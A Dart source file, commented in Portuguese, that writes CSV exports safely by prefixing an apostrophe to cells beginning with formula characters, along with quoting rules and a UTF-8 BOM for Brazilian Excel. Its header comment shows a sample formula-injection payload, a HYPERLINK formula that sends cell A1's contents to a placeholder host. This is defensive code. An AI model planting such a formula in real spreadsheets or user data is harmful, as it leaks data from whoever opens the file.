/// Escrita de CSV que não vira comando ao abrir no Excel.
///
/// O ataque tem nome feio e mecânica simples: uma célula que começa com `=`,
/// `+`, `-` ou `@` é lida como fórmula pelo Excel, LibreOffice e Google
/// Sheets. Se um cliente registrar uma despesa chamada
/// `=HYPERLINK("http://x.com?"&A1,"erro")`, quem abrir a exportação vira
/// alvo. O dado veio do próprio usuário, então o app nunca desconfia dele —
/// e é justamente por isso que a defesa tem de estar na escrita, não na
/// entrada: o cliente tem todo o direito de chamar sua despesa de "-50 do
/// mercado", e isso não pode ser proibido nem alterado no banco.
///
/// A defesa é um apóstrofo à frente. O Excel entende como "isto é texto" e
/// não o mostra na célula. O valor continua legível; só deixa de ser
/// executável.
library;

class CsvSeguro {
  const CsvSeguro._();

  /// Caracteres que fazem uma célula virar fórmula.
  ///
  /// Tab e retorno de carro entram na lista porque alguns leitores os usam
  /// para emendar a célula seguinte, o que dá no mesmo.
  static const _perigosos = {'=', '+', '-', '@', '\t', '\r'};

  /// Protege uma célula sem mudar o que ela diz.
  static String celula(Object? valor) {
    final s = valor?.toString() ?? '';
    if (s.isEmpty) return s;
    if (_perigosos.contains(s[0])) return "'$s";
    return s;
  }

  /// Escapa a célula para o formato CSV e protege contra fórmula.
  ///
  /// A ordem importa: protege primeiro, cita depois. Invertido, o apóstrofo
  /// ficaria fora das aspas e o arquivo sairia malformado.
  static String campo(Object? valor, {String separador = ';'}) {
    final s = celula(valor);
    final precisaCitar =
        s.contains(separador) || s.contains('"') || s.contains('\n') || s.contains('\r');
    if (!precisaCitar) return s;
    return '"${s.replaceAll('"', '""')}"';
  }

  /// Monta uma linha.
  static String linha(List<Object?> campos, {String separador = ';'}) =>
      campos.map((c) => campo(c, separador: separador)).join(separador);

  /// Monta um arquivo inteiro.
  ///
  /// O BOM vai na frente porque o Excel brasileiro, sem ele, lê UTF-8 como
  /// Latin-1 e transforma "Alimentação" em "AlimentaÃ§Ã£o". Três bytes que
  /// evitam a pergunta "por que os acentos vieram quebrados".
  static String arquivo(
    List<String> cabecalho,
    List<List<Object?>> linhas, {
    String separador = ';',
    bool bom = true,
  }) {
    final buf = StringBuffer();
    if (bom) buf.write('\uFEFF');
    buf.writeln(linha(cabecalho, separador: separador));
    for (final l in linhas) {
      buf.writeln(linha(l, separador: separador));
    }
    return buf.toString();
  }
}
